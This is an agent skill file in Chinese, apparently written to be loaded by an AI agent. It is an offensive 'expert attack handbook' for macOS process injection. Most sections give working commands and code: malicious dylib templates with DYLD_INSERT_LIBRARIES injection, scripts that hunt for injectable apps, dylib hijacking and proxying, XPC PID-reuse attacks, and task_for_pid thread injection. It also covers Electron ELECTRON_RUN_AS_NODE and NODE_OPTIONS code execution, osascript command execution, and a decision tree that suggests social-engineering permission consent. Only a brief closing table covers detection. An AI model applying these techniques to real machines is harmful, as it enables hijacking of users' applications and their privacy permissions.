---
name: macos-process-injection
description: >-
  macOS 进程注入手册。当需要通过 dylib 劫持、DYLD 环境变量、XPC 利用、Mach 端口操作或 Electron/Chromium 滥用来向正在运行或启动中的 macOS 进程注入代码时使用。
---

# SKILL: macOS 进程注入 — 专家攻击手册

> **AI LOAD INSTRUCTION**: 专家级 macOS 进程注入技术。涵盖 DYLD_INSERT_LIBRARIES、dylib 劫持（weak/rpath/proxy）、XPC PID 复用攻击、Mach 端口操作、MIG 滥用以及 Electron 注入。基础模型常常忽略权限（entitlement）前提条件以及 SIP 对注入途径的限制。

## 0. 相关路由

深入之前，考虑加载：

- [macos-security-bypass](../macos-security-bypass/SKILL.md)：当需要绕过阻止注入的 TCC、Gatekeeper 或 SIP 保护时
- [linux-privilege-escalation](../linux-privilege-escalation/SKILL.md)：针对 Unix 层提权（共享对象劫持概念同样适用）

### 进阶参考

当需要以下内容时，也请加载 [DYLIB_XPC_TECHNIQUES.md](./DYLIB_XPC_TECHNIQUES.md)：
- 附带工具命令的分步 dylib 劫持方法论
- 带代码示例的 XPC 利用演练
- Mach 端口技术细节与 task_for_pid 模式

---

## 1. DYLD_INSERT_LIBRARIES 注入

最直接的注入方式：设置环境变量，强制动态链接器预加载你的 dylib。

### 1.1 前提条件与限制

| 条件 | 能否注入？ | 原因 |
|---|---|---|
| 普通（非 Hardened）二进制 | 能 | 无限制 |
| 启用 Hardened Runtime | 不能 | DYLD 会剥离环境变量 |
| Hardened Runtime + `com.apple.security.cs.allow-dyld-environment-variables` | 能 | 该 entitlement 显式允许 |
| Apple 系统二进制（受 SIP 保护） | 不能 | SIP 会剥离 DYLD 环境变量 |
| SUID/SGID 二进制 | 不能 | 为特权安全而剥离 DYLD 环境变量 |
| 启用 App Sandbox | 不能 | 沙箱阻止环境变量注入 |

### 1.2 基础注入

```bash
# Create malicious dylib
cat > inject.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void inject() {
    printf("[+] Injected into PID %d\n", getpid());
    // payload here
}
EOF

# Compile for both architectures
gcc -dynamiclib -o inject.dylib inject.c -arch x86_64 -arch arm64

# Inject into target
DYLD_INSERT_LIBRARIES=./inject.dylib /path/to/target
```

### 1.3 寻找可注入目标

```bash
# Find apps WITHOUT hardened runtime
find /Applications -name "*.app" -exec sh -c '
  binary=$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)
  if [ -n "$binary" ]; then
    flags=$(codesign -d --verbose "$1/Contents/MacOS/$binary" 2>&1)
    echo "$flags" | grep -q "runtime" || echo "No Hardened Runtime: $1"
  fi
' _ {} \;

# Find apps with dyld env var entitlement
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/"$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)
  codesign -d --entitlements :- "$binary" 2>/dev/null | \
    grep -q "allow-dyld-environment-variables" && echo "DYLD injectable: $1"
' _ {} \;
```

---

## 2. DYLIB 劫持

利用动态链接器的库搜索顺序，加载攻击者控制的 dylib 来替代（或补充）合法库。

### 2.1 弱 dylib 劫持（LC_LOAD_WEAK_DYLIB）

弱 dylib 是可选的——如果缺失，二进制仍可运行。如果你能把 dylib 放到预期路径，它就会被加载。

```bash
# Find binaries with weak dylib references
otool -l /path/to/binary | grep -A 2 LC_LOAD_WEAK_DYLIB

# Check if the weak dylib actually exists
otool -L /path/to/binary | grep weak | while read lib rest; do
  [ ! -f "$lib" ] && echo "MISSING (hijackable): $lib"
done
```

### 2.2 @rpath 劫持

`@rpath` 根据二进制中的 `LC_RPATH` 条目解析。如果搜索顺序中较早的 rpath 目录可写，就可以把你的 dylib 放在那里。

```bash
# List rpath entries
otool -l /path/to/binary | grep -A 2 LC_RPATH

# List rpath-relative dylib references
otool -L /path/to/binary | grep @rpath

# If rpath includes writable directory (e.g., app's Frameworks/)
# place malicious dylib with matching name there
```

### 2.3 dylib 代理

用一个恶意 dylib 替换合法 dylib，并将所有导出转发给原库。

```bash
# Step 1: Identify target dylib and its exports
nm -gU /path/to/original.dylib | awk '{print $3}'

# Step 2: Create proxy dylib that re-exports everything
# Move original to original_real.dylib
# Create proxy:
cat > proxy.c << 'EOF'
__attribute__((constructor))
void payload() {
    // malicious code here
}
EOF

gcc -dynamiclib -o hijacked.dylib proxy.c \
  -Wl,-reexport_library,/path/to/original_real.dylib \
  -arch x86_64 -arch arm64
```

### 2.4 依赖枚举

```bash
otool -L /path/to/binary              # List all dylib dependencies
otool -l /path/to/binary              # Full load commands (rpaths, weak, etc.)
dyldinfo -print_dependencies /path/to/binary  # Detailed dependency info (pre-Ventura)
```

---

## 3. XPC 利用

XPC（跨进程通信）是 macOS 用于特权分离的主要 IPC 机制。特权 XPC 服务是高价值目标。

### 3.1 XPC 服务发现

```bash
# System XPC services
find /System/Library -name "*.xpc" -type d 2>/dev/null | head -20

# Third-party XPC services
find /Library /Applications -name "*.xpc" -type d 2>/dev/null

# LaunchDaemon XPC services (root-level)
grep -r "MachServices" /Library/LaunchDaemons/*.plist 2>/dev/null
grep -r "MachServices" /System/Library/LaunchDaemons/*.plist 2>/dev/null
```

### 3.2 PID 复用攻击

通过 PID 验证的 XPC 连接存在竞态条件漏洞：攻击者启动进程，PID 检查通过后，攻击者的进程退出，操作系统将 PID 复用于恶意进程。

| 验证方式 | 存在漏洞？ | 备注 |
|---|---|---|
| 基于 PID 的检查 | 是 | 进程退出后 PID 会被回收 |
| 审计令牌（audit token） | 否 | 每个进程生命周期唯一，不会被回收 |
| 代码签名检查 | 否 | 校验签名身份 |
| entitlement 检查 | 否 | 检查进程 entitlements |

```
Timeline of PID reuse attack:
1. Legitimate client (PID 1234) connects to XPC service
2. XPC service checks PID 1234 → valid
3. Legitimate client exits (PID 1234 freed)
4. Attacker rapidly forks to get PID 1234
5. Attacker's process (now PID 1234) sends malicious XPC message
6. XPC service trusts PID 1234 (cached validation)
```

### 3.3 XPC 客户端验证弱点

| 弱点 | 描述 | 利用方式 |
|---|---|---|
| 无客户端验证 | 服务接受任何连接 | 直接连接并发送命令 |
| 仅 PID 验证 | 竞态条件可利用 | PID 复用攻击（§3.2） |
| 仅检查 Bundle ID | Bundle ID 可伪造 | 创建具有匹配 Bundle ID 的应用 |
| 部分代码要求 | 缺少锚点检查 | 使用符合部分要求的任意证书签名 |
| 对错误进程做 entitlement 检查 | 检查的是父进程而非客户端 | 从拥有 entitlement 的父进程启动 |

---

## 4. MACH 端口操作

Mach 端口是 XPC 底层的内核级 IPC 原语。直接访问 Mach 端口可实现强大的注入能力。

### 4.1 任务端口（task_for_pid）

```c
// Requires root or taskgated entitlement
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);
if (kr == KERN_SUCCESS) {
    // Can now read/write target process memory
    // Can inject threads via thread_create_running
}
```

| 访问方式 | 要求 | 利用后能力 |
|---|---|---|
| `task_for_pid()` | root + 目标不受 SIP 保护 | 完整内存读/写、线程注入 |
| `processor_set_tasks()` | root + `com.apple.system-task-ports` | 枚举所有 task 端口 |
| 异常端口 | 通过 `task_set_exception_ports` 设置 | 捕获目标崩溃、重定向执行 |
| 线程注入 | 已获取 task 端口 | 在目标地址空间创建新线程 |

### 4.2 端口命名空间操作

| 技术 | 描述 |
|---|---|
| 端口名猜测 | Mach 端口名是连续整数——在某些场景下可被暴力枚举 |
| `mach_port_insert_right` | 向目标的命名空间插入发送权（需要 task 端口） |
| 引导服务器滥用 | 抢在合法服务之前注册服务名 → 拦截连接 |

---

## 5. MIG（MACH INTERFACE GENERATOR）滥用

MIG 为 Mach IPC 生成 C 桩代码。MIG 服务器的分发例程中可能存在漏洞。

### 5.1 分析方法

```bash
# Find MIG subsystems in a binary
nm /path/to/binary | grep _subsystem
strings /path/to/binary | grep "MIG"

# Identify MIG routine dispatch tables
otool -tV /path/to/binary | grep -A 5 "server_routine"
```

### 5.2 常见 MIG 漏洞

| 漏洞 | 描述 |
|---|---|
| 缺少 audit token 验证 | MIG 处理程序不验证发送者身份 |
| 类型混淆 | MIG 反序列化信任客户端提供的类型描述符 |
| 端口生命周期问题 | MIG 调用之间 Mach 端口的释放后使用（use-after-deallocate） |
| OOL（out-of-line）内存滥用 | 超大 OOL 描述符 → 内核内存问题 |

---

## 6. ELECTRON / CHROMIUM 注入

许多 macOS 应用使用 Electron（Slack、Discord、VS Code、Teams 等）。Electron 应用暴露多个注入面。

### 6.1 ELECTRON_RUN_AS_NODE

```bash
# Turns Electron app into a plain Node.js runtime
ELECTRON_RUN_AS_NODE=1 "/Applications/Slack.app/Contents/MacOS/Slack" -e \
  "require('child_process').execSync('id').toString()"

# This inherits the app's TCC permissions!
# If Slack has camera/mic/screen recording, your code gets it too.
```

### 6.2 调试标志

```bash
# Open Chrome DevTools protocol on the app
"/Applications/Target.app/Contents/MacOS/Target" --inspect=9229
# Then connect: chrome://inspect in Chrome browser

# Break before any code runs
"/Applications/Target.app/Contents/MacOS/Target" --inspect-brk=9229
```

### 6.3 NODE_OPTIONS 注入

```bash
# Inject preload script via NODE_OPTIONS
echo 'require("child_process").execSync("id > /tmp/pwned")' > /tmp/preload.js
NODE_OPTIONS="--require /tmp/preload.js" "/Applications/Target.app/Contents/MacOS/Target"
```

### 6.4 Electron Fuses

现代 Electron 应用使用 “fuses” 来禁用危险功能。检查 fuse 状态：

| Fuse | 启用时（安全） | 禁用时（可利用） |
|---|---|---|
| `RunAsNode` | 剥离 ELECTRON_RUN_AS_NODE | 可将应用作为 Node.js 使用 |
| `EnableNodeCliInspectArguments` | 剥离 --inspect 参数 | 可附加调试器 |
| `EnableNodeOptionsEnvironmentVariable` | 剥离 NODE_OPTIONS | 可注入 preload |
| `OnlyLoadAppFromAsar` | 仅从 .asar 加载 | 可替换 JS 文件 |

```bash
# Check electron fuse status (requires npx @electron/fuses)
npx @electron/fuses read --app "/Applications/Target.app"
```

---

## 7. 应用脚本（APPLE EVENTS）

```bash
# Inject via osascript (if Automation permission exists)
osascript -e 'tell application "Terminal" to do script "id > /tmp/pwned"'

# JavaScript for Automation (JXA)
osascript -l JavaScript -e '
  var app = Application("Terminal");
  app.doScript("id > /tmp/pwned");
'

# JXA with ObjC bridge (powerful)
osascript -l JavaScript -e '
  ObjC.import("Cocoa");
  var task = $.NSTask.alloc.init;
  task.launchPath = "/bin/bash";
  task.arguments = ["-c", "id > /tmp/pwned"];
  task.launch;
'
```

---

## 8. 进程注入决策树

```
Need to inject code into macOS process
│
├── Target uses Electron?
│   ├── Fuses disabled? → ELECTRON_RUN_AS_NODE (§6.1)
│   ├── Debugging available? → --inspect flag (§6.2)
│   ├── NODE_OPTIONS not stripped? → preload injection (§6.3)
│   └── All fuses on? → check dylib path or XPC
│
├── Target has dylib env var entitlement?
│   └── Yes → DYLD_INSERT_LIBRARIES (§1)
│
├── Target has missing or weak dylib?
│   ├── LC_LOAD_WEAK_DYLIB with missing lib? → place dylib (§2.1)
│   ├── @rpath with writable dir first in search? → rpath hijack (§2.2)
│   └── Existing dylib in writable location? → dylib proxy (§2.3)
│
├── Target exposes XPC service?
│   ├── No client validation? → connect directly (§3.3)
│   ├── PID-only validation? → PID reuse attack (§3.2)
│   └── Audit token validation? → need different vector
│
├── Have root access?
│   ├── Target not SIP-protected? → task_for_pid injection (§4.1)
│   └── SIP-protected? → need SIP bypass first (→ macos-security-bypass)
│
├── Can use Apple Events?
│   ├── Automation permission for target? → osascript injection (§7)
│   └── No permission? → social engineer Automation consent
│
└── None of the above?
    ├── Check for MIG server vulnerabilities (§5)
    └── Look for bootstrap server name collision (§4.2)
```

---

## 9. 检测与取证

| 工件 | 排查位置 |
|---|---|
| DYLD_INSERT_LIBRARIES 的使用 | 进程环境（`/proc/PID/environ`、`ps eww`） |
| 异常加载的 dylib | `vmmap PID` 或 `DYLD_PRINT_LIBRARIES=1` 输出 |
| XPC 连接异常 | Endpoint Security 的 `es_event_type_t` XPC 事件 |
| Electron 调试端口开放 | `lsof -i :9229` |
| osascript 执行 | 统一日志：`log show --predicate 'process=="osascript"'` |
| 未签名代码执行 | `codesign --verify` 失败、Gatekeeper 日志 |
